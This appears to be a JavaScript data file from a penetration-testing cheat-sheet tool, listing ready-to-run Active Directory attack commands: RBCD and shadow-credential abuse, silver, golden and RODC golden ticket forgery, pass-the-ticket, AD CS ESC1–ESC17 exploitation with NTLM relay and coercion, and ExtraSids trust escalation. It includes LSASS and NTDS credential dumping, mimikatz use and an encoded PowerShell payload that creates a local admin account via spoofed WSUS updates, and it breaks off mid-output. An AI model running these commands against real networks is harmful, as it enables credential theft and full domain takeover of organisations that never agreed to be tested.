usefullCommandList["ad_techniques"] = [
    {
        chapter: "1. Permission attacks",
        chapter_commands: [
            {
                "title": "Resource-based Constrained Delegation (RBCD) impacket",
                "explanation": "Use 'impacket' to perform Resource-based Constrained Delegation (RBCD) attack in Active Directory.",
                "language": synt_bash,
                "command": "rbcd # resource-based constrained delegation attack",
                "command_variation": ``,
                "command_list": [
                    {
                        "description": "RBCD ",
                        "command": `##### REQUIREMENTS
# - (machine) account with an SPN you control
# - Control over a account that has delegation rights to the target

##### REFERENCE:
https://www.hackingarticles.in/genericall-active-directory-abuse/

# 1. Abuse 'MachineAccountQuota' to create a computer account OR use an existing account you control
addcomputer.py -method SAMR -dc-ip {{RHOST}} -computer-pass MachinePassTest321 -computer-name machineAccountTest {{DOMAIN}}.{{ROOTDNS}}/{{USERNAME}}:'{{PASSWORD}}'

# 2a. OPTIONAL: check delegation rights
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --find-delegation

# 2b Rewrite DC's 'AllowedToActOnBehalfOfOtherIdentity' properties - grants delegation rights.
# delegate-to = target machine to gain access to
# delegate-from = account allowed to impersonate users (needs SPN)
rbcd.py {{DOMAIN}}.{{ROOTDNS}}/{{USERNAME}}:'{{PASSWORD}}' -action write -delegate-to '<TARGET_OBJECT>' -delegate-from 'machineAccountTest$' -dc-ip {{RHOST}}

# 3. Generate a service ticket for CIFS
getST.py {{DOMAIN}}.{{ROOTDNS}}/'machineAccountTest$':MachinePassTest321 -spn cifs/{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}} -impersonate '<TARGET_OBJECT>' -dc-ip {{RHOST}}

# 4. Export the .ccache file for kerberos authentication
export KRB5CCNAME=$(pwd)/administrator@cifs_{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}@{{DOMAIN}}.{{ROOTDNS}}.ccache

# 5. Exploit as the administrator user
psexec.py {{DOMAIN}}.{{ROOTDNS}}/administrator@{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}} -k -no-pass -dc-ip {{RHOST}}
secretsdump.py {{DOMAIN}}.{{ROOTDNS}}/administrator@{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}} -k -no-pass -dc-ip {{RHOST}}
`
                    },
                ]
            },
            {
                "title": "owns permissions",
                "explanation": "Use 'dacledit.py' and 'net rpc' to exploit 'owns' permissions in Active Directory.",
                "language": synt_bash,
                "command": "dacledit/ net rpc # 'owns' permissions attack",
                "command_variation": `##### REQUIREMENTS:
- "Owns" permissions on the target object (e.g. target group)

##### REFERENCE:
# N/A

##### START exploitation

# step 1: grant yourself the 'WriteMembers' permission on a target group, so you can add yourself to that group
dacledit.py -action 'write' -rights 'WriteMembers' -principal '<user_that_gets_writemembers_permission>' -target-dn 'CN=<GROUP>,CN=<USERS>,DC={{DOMAIN}},DC={{ROOTDNS}}' '{{DOMAIN}}.{{ROOTDNS}}'/'{{USERNAME}}':'{{PASSWORD}}'

# step 2: add the target user to the target group
net rpc group addmem "<GROUP>" "{{USERNAME}}" -U '{{DOMAIN}}.{{ROOTDNS}}'/'{{USERNAME}}'%'{{PASSWORD}}' -S "{{DOMAIN}}.{{ROOTDNS}}"

##### END exploitation`
            },
            {
                "title": "GenericAll permissions # shadow credentials",
                "explanation": "Use 'pywhisker' to exploit 'Genericall' permissions in Active Directory.",
                "language": synt_bash,
                "command": "pywhisker / certipy # shadowcredentials attack (GenericAll permissions)",
                "command_variation": `##### REQUIREMENTS:
- "GenericAll" permissions on the target object (e.g. target group)

##### REFERENCE:
# https://www.hackingarticles.in/shadow-credentials-attack/

##### START exploitation
# OPTION 1 - utilizing certipy shadow auto
certipy shadow auto -u '{{USERNAME}}'@'{{DOMAIN}}.{{ROOTDNS}}' -p '{{PASSWORD}}' -account '<target_account>'

# OPTION 2 - ALL STEPS: To abuse the 'GenericAll' permissions use pywhisker

# step 1. add a new shadow credential to the target account
pywhisker.py -d "{{DOMAIN}}.{{ROOTDNS}}" -u "{{USERNAME}}" -p "{{PASSWORD}}" --target "<targetAccount>" --action "add"

# step 2. verify the shadow credentials have been added
pywhisker.py -d "{{DOMAIN}}.{{ROOTDNS}}" -u "{{USERNAME}}" -p "{{PASSWORD}}" --target "<targetAccount>" --action "list"

# step 3. retrieve the 'aes' key of the shadow credential
gettgtpkinit.py -cert-pfx "<CERT.pfx>" -pfx-pass <pfx-pass> {{DOMAIN}}.{{ROOTDNS}}/<targetAccount> <targetAccount>.ccache

# step 4. export the .ccache file for kerberos authentication
export KRB5CCNAME=$(pwd)/<targetAccount>.ccache

# step 5. get the hash of the user
getnthash.py -key <aes-hash> {{DOMAIN}}.{{ROOTDNS}}/<targetAccount>

##### END exploitation`
            },
        ]
    },
    {
        chapter: "2. Ticket attacks",
        chapter_commands: [
            {
                "title": "Silver ticket attack",
                "explanation": "Use 'ticketer.py' to retrieve a silver ticket as the 'service administrator user'",
                "language": synt_bash,
                "command": "# silver ticket attack",
                "command_variation": `##### REQUIREMENTS:
- SPN password hash of the service account
- Domain SID
- SPN of the service account

##### DESCRIPTION
# A silver ticket attack forges a TGS ticket using the NTLM hash of a service account, granting full access to that service and any other service using the same SPN.

###
### --- SCENARIO 1: MSSQL SERVICE
###

# In this scenario, we have access to a mssql service as the user \'svc_mssql\' and we want to impersonate the administrator user on the mssql service (cannot be used as cifs).
# When we authenticate normally to the mssql service with a username/password combination, we don't have access to xp_cmdshell (or config)
# We can use ticketer.py to create a silver ticket for the administrator user on the mssql service and enable xp_cmdshell - Kerberos interprets this wrong and allows it.

##### REFERENCE: (Chapter: Impersonate Administrator via silver ticket)
https://medium.com/@0xrave/nagoya-proving-grounds-practice-walkthrough-active-directory-bef41999b46f

##### START exploitation

# 1. create a silver ticket for the administrator user on the mssql service
ticketer.py -nthash '{{HASH}}' -domain-sid '{{DOMAIN-SID}}' -domain '{{DOMAIN}}'.'{{ROOTDNS}}' -spn <SA_USER_SPN> -user-id 500 Administrator 

# 2. export the .ccache file for kerberos authentication
export KRB5CCNAME=$(pwd)/Administrator.ccache

# 3. verify the ticket using klist
klist

# 4. connect with kerberos to the mssql service
mssqlclient.py -k -no-pass {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}

# 5. enable xp_cmdshell and execute a command as the mssql_svc account
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

xp_cmdshell whoami /all

# 6. return a reverse shell
...

##### END exploitation

###
### --- SCENARIO 2: HTTP SERVICE
###
# In this scenario, we have access to the service account 'iis_service'. The http server says that access is denied since we don't have enough privileges.
# triggering the silver ticket attack will allow us to authenticate as the administrator user on the http service.

##### REFERENCE:
# OSCP COURSE: chapter 23

##### START exploitation

# 1. create a silver ticket for the administrator user on the http service
ticketer.py -nthash {{HASH}} -domain-sid '{{DOMAIN-SID}}' -domain '{{DOMAIN}}'.'{{ROOTDNS}}' -spn '<SA_USER_SPN>' -user-id 500 Administrator

# 2. export the .ccache file for kerberos authentication
export KRB5CCNAME=$(pwd)/Administrator.ccache

# 3. verify the ticket using klist
klist

# 4. authenticate to the http service using the silver ticket
curl -v --negotiate -u : http://{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}

### --- START IMPORTANT --- ###

# ServicePrincipalName  
----------------------
HTTP/web04.corp.com   
HTTP/web04             
HTTP/web04.corp.com:80 

# if the request fails, regenerate the silver ticket with a different SPN of the same user (if available) then create the silver ticket with either of these SPNs & repeat from step 2
ticketer.py -nthash 4d28cf5252d39971419580a51484ca09 -domain-sid S-1-5-21-1987370270-658905905-1781884369 -domain corp.com -spn 'HTTP/web04' -user-id 500 Administrator # fails
ticketer.py -nthash 4d28cf5252d39971419580a51484ca09 -domain-sid S-1-5-21-1987370270-658905905-1781884369 -domain corp.com -spn 'HTTP/web04.corp.com' -user-id 500 Administrator # success 

### --- END IMPORTANT --- ###

##### END exploitation
`
            },
            {
                "title": "Golden ticket attack",
                "explanation": "Use 'ticketer.py' to generate a golden ticket for unrestricted access to the entire Active Directory domain.",
                "language": synt_bash,
                "command": "# Golden ticket attack",
                "command_variation": `##### REQUIREMENTS:
# - password hash of the krbtgt account
# - Domain SID

##### DESCRIPTION
# A golden ticket attack gives you unrestricted access to the entire Active Directory domain by forging a TGT ticket using the NTLM hash of the krbtgt account.

##### REFERENCE:
https://www.thehacker.recipes/ad/movement/kerberos/forged-tickets/golden

##### START exploitation

# 1. generate a ticket using the hash of the krbtgt account
ticketer.py -nthash '{{HASH}}' -domain-sid '{{DOMAIN_SID}}' -domain '{{DOMAIN}}'.'{{ROOTDNS}}' 'Administrator'

# 2. export the .ccache file for kerberos authentication
export KRB5CCNAME=$(pwd)/Administrator.ccache

# 3. verify the ticket using klist
klist

# 4. authenticate to the target service using the golden ticket
psexec.py -k '{{HOSTNAME}}'.'{{DOMAIN}}'.'{{ROOTDNS}}' -dc-ip {{RHOST}}

##### END exploitation
`
            },
            {
                "title": "Golden ticket attack - RODC",
                "explanation": "Use multiple tools to generate a golden ticket for a RODC, and retrieve the administrator hash",
                "language": synt_bash,
                "command": "# Golden ticket attack - RODC",
                "command_variation": `##### REQUIREMENTS:
# - Administrative access to the RODC
# - AES256_hmac hash of the krbtgt account (krbtgt_xxxx) on the RODC
# - Permissions to clear the RODCs deny list and add the administrator user to the allow list of the RODC
# - Domain SID
# - RODC number

##### DESCRIPTION
# A golden ticket attack on a RODC is a bit different than a normal golden ticket attack, since you need to first clear the deny list of the RODC and add the administrator user to the allow list of the RODC. Then you can forge a golden ticket for the RODC and retrieve the administrator hash by requesting a TGS ticket for the krbtgt service.

##### REFERENCE:
https://www.thehacker.recipes/ad/movement/kerberos/forged-tickets/rodc-golden-tickets
https://www.thehacker.recipes/ad/movement/credentials/dumping/kerberos-key-list

##### START exploitation

# set the .ccache file of the RODC admin account
export KRB5CCNAME=administrator@cifs_RODC01.garfield.htb@GARFIELD.HTB.ccache

# 1. using nxc, upload mimikatz
nxc smb RODC01.{{DOMAIN}}.{{ROOTDNS}} -k --use-kcache --put-file mimikatz.exe '/users/administrator/desktop/mimikatz.exe'

# 2. execute the mimikatz module 'lsa /inject' and take note of the krbtgt_xxxx AES256_hmac hash
nxc smb RODC01.{{DOMAIN}}.{{ROOTDNS}} -k --use-kcache -x 'C:\\Users\\Administrator\\desktop\\mimikatz.exe "privilege::debug" "lsadump::lsa /inject" exit'

# 3. hash retrieved for the krbtgt_xxxx, account (RODCX), For example:
aes256_hmac       (4096) : d6c93cbe006372adb8403630f9e86594f52c8105a52f9b21fef62e9c7a75e240

# 4. clear the 'msDS-NeverRevealGroup' object and add the administrator object tot the 'msDS-RevealOnDemandGroup'. Then check the values
# msDS-NeverRevealGroup - The RODC's deny list: principals whose credentials are never allowed to be cached. Takes precedence over the allow list.
# msDS-RevealOnDemandGroup - The RODC's allow list: principals whose credentials are allowed to be cached for local authentication.
Set-ADcomputer RODC01 -Clear msDS-NeverRevealGroup
Set-ADComputer RODC01 -Add @{'msDS-RevealOnDemandGroup' = 'CN=Administrator,CN=Users,DC={{DOMAIN}},DC={{ROOTDNS}}'}
Get-ADComputer RODC01 -Properties msDS-RevealOnDemandGroup,msDS-NeverRevealGroup

# 5. upload rubeus.exe on a domain-joined computer (use rubeus 4.7 or above) - https://github.com/r3motecontrol/Ghostpack-CompiledBinaries
nxc smb {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}} -k --use-kcache --put-file Rubeus.exe '/users/administrator/desktop/rubeus.exe'

# 6. forge a RODC golden ticket using the krbtgt_xxxx file hash, and save the ticket as a .kirbi file
.\\Rubeus.exe golden /rodcNumber:<KRBTGT_NUMBER> /flags:forwardable,renewable,enc_pa_rep /nowrap /outfile:ticket.kirbi /aes256:<KRBTGT_HMAC_256_AES_KEY> /user:Administrator /id:500 /domain:{{DOMAIN}}.{{ROOTDNS}} /sid:{{DOMAIN-SID}}

# 7. request the administrator hash
.\\Rubeus.exe asktgs /enctype:aes256 /keyList /service:krbtgt/{{DOMAIN}}.{{ROOTDNS}} /dc:{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}} /ticket:generated_ticket_.kirbi /nowrap

# Administrator hash EXAMPLE
2B576ACBE6BCFDA7294D6BD18041B8FE

# 8. once the administrator hash is retrieved, you can use other tools like evil-winrm or psexec.py to logon to the domain controller as "administrator" user
evil-winrm -i {{RHOST}} -u {{USERNAME}} -H {{HASH}}

##### END exploitation
`
            },
            {
                "title": "PTT (pass the ticket attack)",
                "explanation": "use PTT (pass the ticket) to authenticate with a forged Kerberos ticket in an Active Directory environment.",
                "language": synt_bash,
                "command": "# pass the ticket attack",
                "command_variation": `##### REQUIREMENTS:
# - Access to TGT or TGS ticket in .kirbi or .ccache format

##### DESCRIPTION
# A pass the ticket (PTT) attack involves using a forged Kerberos ticket to authenticate to services within an Active Directory environment without needing the user's password. One manner on retrieving such a ticket is through the lsassy module of nxc

##### REFERENCE:
# https://www.thehacker.recipes/ad/movement/kerberos/ptt

##### START exploitation

# 1. dump the LSASS memory, retrieve all TGT/TGS and NTLM hashes
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -d '{{DOMAIN}}'.'{{ROOTDNS}}' -M lsassy

# 2. all TGS/TGT tickets will be saved in '~/.nxc/modules/lsassy'
...

# 3. select a TGT file, and export the KRB5CCNAME to make use of the TGT file
export KRB5CCNAME=$(pwd)/{{TGT_FILE}}

# 4. verify if the ticket is loaded
klist

# 5. authenticate to the target service using the ticket
nxc smb 192.168.242.0/24 -u dave --use-kcache

# 6. alternatively, use impacket tools to authenticate using the ticket
psexec.py -k '{{HOSTNAME}}'.'{{DOMAIN}}'.'{{ROOTDNS}}'

# SMB
smbclient.py -k -no-pass '{{HOSTNAME}}'.'{{DOMAIN}}'.'{{ROOTDNS}}'

# list shares: shares
# connect to share: use <sharename>

##### END exploitation
`
            },
        ]
    },
    {
        chapter: "3. Certificate attacks",
        chapter_commands: [
            {
                "title": "Ticket attacks (certipy)",
                "explanation": "Use 'certipy' to scan for and exploit vulnerable Active Directory Certificate Services (AD CS) - ESC1, ESC7, ESC16, ESC17",
                "language": synt_bash,
                "command": "certipy # Certighost, ESC",
                "command_variation": ``,
                "command_list": [
                    {
                        "description": "certighost",
                        "command": `# 1. Run certighost as root
# reference: https://github.com/aniqfakhrul/CVE-2026-54121
certighost.py -d '{{DOMAIN}}'.'{{ROOTDNS}}' -u '{{USERNAME}}' -p '{{PASSWORD}}' --dc-ip {{RHOST}}
`
                    },
                    {
                        "description": "ESC1",
                        "command": `##### REQUIREMENTS:
# it is verified that the CA is vulnerable to the ESC1 template attack, utilizing the following command:
certipy find -u '{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}' -p '{{PASSWORD}}' -dc-ip {{RHOST}} -vulnerable -enabled

##### reference:
# https://www.thehacker.recipes/ad/movement/adcs/certificate-templates#esc1-template-allows-san

##### START exploitation
# the following parameters (-ca, -template) can be found in the certipy scan output
# -ca (name of the domain CA)
# -template (name of the vulnerable template)
# -upn (name of the account in e-mail format, e.g: adminstrator@domain.local)

# step 1: request a certificate using the vulnerable template for the administrator user
certipy req -u '{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}' -p '{{PASSWORD}}' -dc-ip '{{RHOST}}' -target "{{RHOST}}" -ca '{{CA-NAME}}' -template '<VULNERABLE_TEMPLATE>' -upn 'administrator@{{DOMAIN}}.{{ROOTDNS}}' -sid '{{DOMAIN-SID}}-500'

# for example:
# certipy req -u 'Ryan.Cooper@sequel.htb' -p 'NuclearMosquito3' -dc-ip '10.129.228.253' -target '10.129.228.253' -ca 'sequel-DC-CA' -template 'UserAuthentication' -upn 'administrator@sequel.htb'

# returns the administrator.pfx file in the current directory

# step 2: set the time (for time synchronization - exegol security distribution)
faketime "$(rdate -n {{RHOST}} -p | awk '{print $2, $3, $4}' | date -f - "+%Y-%m-%d %H:%M:%S")" zsh

# step 3: retrieve the administrator NTLM hash directly
certipy auth -pfx "administrator.pfx" -dc-ip '{{RHOST}}' -username 'administrator' -domain '{{DOMAIN}}.{{ROOTDNS}}'

# step 4: save the NTLM hash and execute the secretsdump/psexec etc. command
...

##### END EXPLOITATION`
                    },
                    {
                        "description": "ESC7",
                        "command": `##### REQUIREMENTS:
# it is verified that the CA is vulnerable to the ESC7 template attack, utilizing the following command:
certipy find -u '{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}' -p '{{PASSWORD}}' -dc-ip {{RHOST}} -vulnerable -enabled

##### reference:
# https://www.thehacker.recipes/ad/movement/adcs/access-controls#esc7-abusing-subca
# https://www.rbtsec.com/blog/active-directory-certificate-attack-esc7/

##### START exploitation
# the following parameters (-ca, -template) can be found in the certipy scan output
# -ca (name of the domain CA)
# -template (name of the vulnerable template)
# -upn (name of the account in e-mail format, e.g: adminstrator@domain.local)

# add a new officer (grant the user the 'Manage Certificates' rights)
certipy ca -u "{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}" -p '{{PASSWORD}}' -dc-ip "{{RHOST}}" -target-ip "{{RHOST}}" -ca '{{CA-NAME}}' -add-officer '{{USERNAME}}'

# OPTIONAL
# display enabled certificate template
certipy ca -u "{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}" -p '{{PASSWORD}}' -dc-ip "{{RHOST}}" -target-ip "{{RHOST}}" -ca '{{CA-NAME}}' -list-templates

# Enable SubCa certificate template
certipy ca -u "{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}" -p '{{PASSWORD}}' -dc-ip "{{RHOST}}" -target-ip "{{RHOST}}" -ca '{{CA-NAME}}' -enable-template 'SubCA'

# issue a request (This will fail, save the key)
certipy req -u "{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}" -p '{{PASSWORD}}' -target '{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}' -target-ip "{{RHOST}}" -ca '{{CA-NAME}}' -template SubCA -upn administrator@{{DOMAIN}}.{{ROOTDNS}} -dc-ip "{{RHOST}}"

# verify the issues request
certipy ca -u "{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}" -p '{{PASSWORD}}'  -ca '{{CA-NAME}}' -target '{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}' -target-ip "{{RHOST}}" -issue-request <ticket_id> -dc-ip "{{RHOST}}"

# retrieve the issued request
certipy req -u "{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}" -p '{{PASSWORD}}' -ca '{{CA-NAME}}' -dc-ip "{{RHOST}}" -template SubCA -target '{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}' -target-ip "{{RHOST}}" -upn administrator@{{DOMAIN}}.{{ROOTDNS}} -retrieve <ticket_id>

# Convert the .pfx file to .ccache, and use Kerberos to auth
gettgtpkinit.py -cert-pfx 'administrator.pfx' 'manager'.'htb'/'administrator' 'administrator.ccache' -dc-ip {{RHOST}}

# dump ntds
nxc smb {{RHOST}} --use-kcache --ntds 

##### END EXPLOITATION`
                    },
                    {
                        "description": "ESC8",
                        "command": `##### REQUIREMENTS:
# it is verified that the CA is vulnerable to the ESC8 template attack, utilizing the following command:
certipy find -u '{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}' -p '{{PASSWORD}}' -dc-ip {{RHOST}} -vulnerable -enabled

##### reference:
# https://www.thehacker.recipes/ad/movement/adcs/unsigned-endpoints#web-endpoint-esc8
# https://www.vaadata.com/en/blog/ad-cs-security-understanding-and-exploiting-esc-techniques/#aioseo-esc8-ntlm-relay-on-ad-cs-web-enrolment

##### START exploitation

# 1. setup a relay, use "DomainController" template if the relayed principal is a DC.  
sudo ntlmrelayx.py -debug -smb2support --target http://{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}/certsrv/certfnsh.asp --adcs --template DomainController

# 2. start the coercion
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M coerce_plus LISTENER={{LHOST}} METHOD=All

# 3. copy the base64 encoded file and save it as base64_encoded.pfx
...

# 4. decode the .pfx file
cat base64_encoded.pfx | base64 -d > dc.pfx

# 5. utilize the .pfx file in order to authenticate/ drop the ntds
nxc smb {{RHOST}} --pfx-cert dc.pfx -u <TARGET_USER> --ntds

## ALTERNATIVE ## 
# 6. alternatively, use gettgtpkinit.py to transform the .pfx file to a .ccache file
gettgtpkinit.py -cert-pfx 'dc.pfx' '{{DOMAIN}}'.'{{ROOTDNS}}'/'ACADEMY-EA-DC01$' 'dc01.ccache' -dc-ip {{RHOST}}

##### END EXPLOITATION`
                    },
                    {
                        "description": "ESC16",
                        "command": `##### REQUIREMENTS:
# it is verified that the CA is vulnerable to the ESC16 template attack, utilizing the following command (certipy v5.02 or above is needed for ESC16):
certipy find -u '{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}' -p '{{PASSWORD}}' -dc-ip {{RHOST}} -vulnerable -enabled

##### REFERENCE
# https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6
# https://youtu.be/KvUC7bakm-E?t=1565
# https://www.thehacker.recipes/ad/movement/adcs/certificate-templates#esc16-security-extension-disabled-on-ca
# HTB: fluffy

##### START EXPLOITATION

# 1. read the UPN (account with permissions over the '<ca_account>' user)
certipy account -u "{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}" -p "{{PASSWORD}}" -dc-ip "{{RHOST}}" -user '<ca_account>' read

# 2. update the UPN of the CA account to 'administrator'
certipy account -u "{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}" -p "{{PASSWORD}}" -dc-ip "{{RHOST}}" -upn 'administrator' -user '<ca_account>' update

# 3. OPTIONAL: retrieve the NT hash of the '<ca_account>' user (which the updated upn)
# certipy shadow -u "{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}" -p "{{PASSWORD}}" -dc-ip "{{RHOST}}" -account '<ca_account>' auto

# 4. request the certificate for the admin user
certipy req -u "<ca_account>@{{DOMAIN}}.{{ROOTDNS}}" -hashes "{{HASH}}" -ca "{{CA-NAME}}" -template 'User' -upn "Administrator@{{DOMAIN}}.{{ROOTDNS}}" -dc-ip "{{RHOST}}"

# 5. update the UPN again
certipy account -u "{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}" -p "{{PASSWORD}}" -dc-ip "{{RHOST}}" -upn '<ca_account>@{{DOMAIN}}.{{ROOTDNS}}' -user '<ca_account>' update

# 6. authenticate 
certipy auth -dc-ip "{{RHOST}}" -pfx 'administrator.pfx' -username 'administrator' -domain "{{DOMAIN}}.{{ROOTDNS}}"

##### END EXPLOITATION`
                    },
                    {
                        "description": "ESC17",
                        "command": `##### REQUIREMENTS:
# it is verified that the CA is vulnerable to the ESC17 template attack, utilizing the following command:
certipy find -u '{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}' -p '{{PASSWORD}}' -dc-ip {{RHOST}} -vulnerable -enabled

##### REFERENCE:
https://blog.digitrace.de/2026/01/using-adcs-to-attack-https-enabled-wsus-clients/
https://wither2rebirth.com/reports/htb-Logging

##### START EXPLOITATION
# 1. identify the WSUS server (if possible)
wsuks -u {{USERNAME}} -p {{PASSWORD}} -d {{DOMAIN}}.{{ROOTDNS}} --dc-ip {{RHOST}} --only-discover

# or on the host itself ("UseWUServer" must be "0x1")
reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU

# 2. identify a suitable certificate template (ESC-17)
certipy find -u '{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}' -p '{{PASSWORD}}' -dc-ip {{RHOST}} -vulnerable -enabled

# 2A. OPTIONAL: add the appropriate DNS record that points to your host as the WSUS server (MUST BE DONE CORRECT IN 1 TIME!)
dnstool -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' --record 'A_RECORD_NAME' --action add -t A --data {{LHOST}} {{RHOST}}

# 3. request and convert the certificate
certipy req -dc-ip {{RHOST}} -u {{USERNAME}} -p {{PASSWORD}} -template <template-name> -target {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}} -ca {{CA-NAME}} -dns wsus.{{DOMAIN}}.{{ROOTDNS}}

# for usage with wsuks, convert it to pem format
openssl pkcs12 -in <wsus_hostname>.pfx -out <wsus_hostname>.pem -nodes --passin pass:

# 4. intercept the WSUS traffic - execute the command (add local admin user: tempUserG:DiffPword951) - takes some time, depening on WSUS configuration (e.g. update frequency)
wsuks --serve-only --WSUS-Server wsus.{{DOMAIN}}.{{ROOTDNS}} --tls-cert <wsus_hostname>.pem -I {{NIC}} -c '/accepteula /s powershell.exe -ExecutionPolicy Bypass -enc bgBlAHQAIAB1AHMAZQByACAAIgB0AGUAbQBwAFUAcwBlAHIARwAiACAAIgBEAGkAZgBmAFAAdwBvAHIAZAA5ADUAMQAiACAALwBhAGQAZAAgADsAIABuAGUAdAAgAGwAbwBjAGEAbABnAHIAbwB1AHAAIABBAGQAbQBpAG4AaQBzAHQAcgBhAHQAbwByAHMAIAAiAHQAZQBtAHAAVQBzAGUAcgBHACIAIAAvAGEAZABkACAAOwAgAHIAZQBnACAAYQBkAGQAIAAiAEgASwBMAE0AXABTAE8ARgBUAFcAQQBSAEUAXABNAGkAYwByAG8AcwBvAGYAdABcAFcAaQBuAGQAbwB3AHMAXABDAHUAcgByAGUAbgB0AFYAZQByAHMAaQBvAG4AXABQAG8AbABpAGMAaQBlAHMAXABTAHkAcwB0AGUAbQAiACAALwB2ACAATABvAGMAYQBsAEEAYwBjAG8AdQBuAHQAVABvAGsAZQBuAEYAaQBsAHQAZQByAFAAbwBsAGkAYwB5ACAALwB0ACAAUgBFAEcAXwBEAFcATwBSAEQAIAAvAGQAIAAxACAALwBmAA=='

# 5. authenticate to WSUS server
evil-winrm -i {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}} -u tempUserG -p DiffPword951

##### END EXPLOITATION`
                    },
                ]
            },
        ]
    },
    {
        chapter: "4. Domain trust attacks",
        chapter_commands: [
            {
                "title": "ExtraSids attack (RaiseChild/ SidHistory)",
                "explanation": "Obtain Domain Admin on Domain A via Domain B",
                "language": synt_bash,
                "command": "ExtraSids # also known as: raisechild, sidhistory",
                "command_variation": ``,
                "command_list": [
                    {
                        "description": "ExtraSids attack (quick)",
                        "command": `# 1. nxc (parent > child || child > parent)
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M raisechild

# impacket RaiseChild.py (needs connection to both)
raiseChild.py '{{CHILDDOMAIN}}'.'{{DOMAIN}}'.'{{ROOTDNS}}'/'{{USERNAME}}':'{{PASSWORD}}' -w golden_ticket.ccache
`
                    },
                    {
                        "description": "Exploit on Linux",
                        "command": `##### REQUIREMENTS:
# - The KRBTGT hash for the child domain
# - The SID for the child domain
# - The name of a target user in the child domain (does not need to exist!)
# - The FQDN of the child domain.
# - The SID of the Enterprise Admins group of the root domain.

##### START EXPLOITATION
# 1. Gather the required ingredients (child domain)
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --ntds | grep -i krbtgt
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --get-sid
hacker
{{CHILDDOMAIN}}.{{DOMAIN}}.{{ROOTDNS}}

# 1B. Gather the required ingredients (parent domain)
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -d {{CHILDDOMAIN}}.{{DOMAIN}}.{{ROOTDNS}} --get-sid

# 2. Use ticketer.py to generate a golden ticket
ticketer.py -nthash {{HASH}} -domain {{CHILDDOMAIN}}.{{DOMAIN}}.{{ROOTDNS}} -domain-sid {{CHILDSID}} -extra-sid {{DOMAIN-SID}}-519 hacker

<...>
[*] Signing/Encrypting final ticket
[*]     PAC_SERVER_CHECKSUM
[*]     PAC_PRIVSVR_CHECKSUM
[*]     EncTicketPart
[*]     EncASRepPart
[*] Saving ticket in hacker.ccache

# 3. Use the ticket
export KRB5CCNAME=$(pwd)/hacker.ccache
nxc smb {{RHOST}} --use-kcache

##### END EXPLOITATION`
                    },
                    {
                        "description": "Exploit on Windows",
                        "command": `##### REQUIREMENTS:
# - The KRBTGT hash for the child domain
# - The SID for the child domain
# - The name of a target user in the child domain (does not need to exist!)
# - The FQDN of the child domain.
# - The SID of the Enterprise Admins group of the root domain.

##### START EXPLOITATION
# 1. Gather the required ingredients (child domain)
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --ntds | grep -i krbtgt
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --get-sid
hacker
{{CHILDDOMAIN}}.{{DOMAIN}}.{{ROOTDNS}}

# 1B. Gather the required ingredients (parent domain)
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -d {{CHILDDOMAIN}}.{{DOMAIN}}.{{ROOTDNS}} --get-sid

# 2. With the gathered ingredients, use mimikatz.exe on the child DC to gather a golden ticket # VANAF HIER VERDER ###############
.\\mimikatz.exe

# within mimikatz (519 for enterprise admin)
kerberos::golden /user:hacker /domain:{{CHILDDOMAIN}}.{{DOMAIN}}.{{ROOTDNS}} /sid:{{CHILDSID}} /krbtgt:{{HASH}} /sids:{{DOMAIN-SID}}-519 /ptt

<...>
 * KrbCred generated

Golden ticket for 'hacker @ {{CHILDDOMAIN}}.{{DOMAIN}}.{{ROOTDNS}}' successfully submitted for current session

# 3. Leave the mimikatz session, then list contents on the parent DC
PS C:\\tools\\mimikatz\\x64> ls \\\\{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}\\c$


    Directory: \\\\ACADEMY-EA-DC01.inlanefreight.local\\c$


Mode              LastWriteTime         \t\t\t\tName
----                \t-------------         \t\t\t\t\t------
